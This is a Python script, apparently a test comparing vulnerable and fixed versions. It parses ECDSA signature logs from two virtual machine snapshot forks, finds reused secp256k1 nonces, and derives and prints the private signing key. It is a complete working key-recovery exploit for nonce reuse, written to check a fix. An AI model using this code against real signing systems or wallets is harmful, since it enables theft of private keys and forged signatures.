"""Harvest signatures from two real snapshot forks and recover the signing key.

Input: the `/ecdsa.txt` pulled from each fork's disk image. Both forks resumed the
same stream position, so generation i used the *same* nonce in both, while the
messages differ (each embeds the fork's own uuid). Two signatures with equal `r`
and different messages leak the private key:

    k = (z1 - z2) / (s1 - s2)  mod n
    d = (s1 * k - z1) / r      mod n

Exit status 0 if the key was recovered, 1 if not (the fixed arm).
"""
import sys

N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
A = 0
G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8,
)


def inv(a, m):
    return pow(a, -1, m)


def p_add(p1, p2):
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and (y1 + y2) % P == 0:
        return None
    lam = ((3 * x1 * x1 + A) * inv(2 * y1, P) if p1 == p2 else (y2 - y1) * inv(x2 - x1, P)) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)


def p_mul(k, pt):
    r = None
    add = pt
    while k:
        if k & 1:
            r = p_add(r, add)
        add = p_add(add, add)
        k >>= 1
    return r


def parse(path):
    pub, gens, reseeded = None, {}, False
    for line in open(path, errors="replace"):
        line = line.strip()
        if line.startswith("# pubkey_x="):
            parts = dict(p.split("=") for p in line[2:].split())
            pub = (int(parts["pubkey_x"], 16), int(parts["pubkey_y"], 16))
        elif line.startswith("# reseeded_at_gen="):
            reseeded = True
        elif line.startswith("GEN "):
            f = dict(p.split("=", 1) for p in line.split()[1:] if "=" in p)
            gens[int(line.split()[1])] = (
                int(f["r"], 16),
                int(f["s"], 16),
                bytes.fromhex(f["msg"]),
            )
    return pub, gens, reseeded


def main():
    a = parse(sys.argv[1])
    b = parse(sys.argv[2])
    print(f"forkA pubkey_x={a[0][0]:064x} reseeded={a[2]} gens={len(a[1])}")
    print(f"forkB pubkey_x={b[0][0]:064x} reseeded={b[2]} gens={len(b[1])}")
    print(f"same public key in both forks={int(a[0] == b[0])}")
    if a[0] != b[0]:
        print("INCONCLUSIVE: keys differ, forks are not siblings")
        return 1

    import hashlib

    def z(msg):
        return int.from_bytes(hashlib.sha256(msg).digest(), "big") % N

    shared = []
    for g in sorted(set(a[1]) & set(b[1])):
        ra, sa, ma = a[1][g]
        rb, sb, mb = b[1][g]
        if ra == rb and ma != mb:
            shared.append((g, ra, sa, ma, sb, mb))

    print(f"generations with a shared nonce and distinct messages: {len(shared)}")
    if not shared:
        print("recovered_key=FAILED")
        print("verdict=safe")
        return 1

    g, r, s1, m1, s2, m2 = shared[0]
    z1, z2 = z(m1), z(m2)
    k = (z1 - z2) * inv(s1 - s2, N) % N
    d = (s1 * k - z1) * inv(r, N) % N
    ok = p_mul(d, G) == a[0]
    print(f"first_shared_generation={g}")
    print(f"recovered_key={'SUCCESS' if ok else 'FAILED'}")
    print(f"matches_pubkey={int(ok)}")
    print(f"verdict={'KEY_COMPROMISED' if ok else 'inconclusive'}")
    if ok:
        print(f"privkey={d:064x}")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
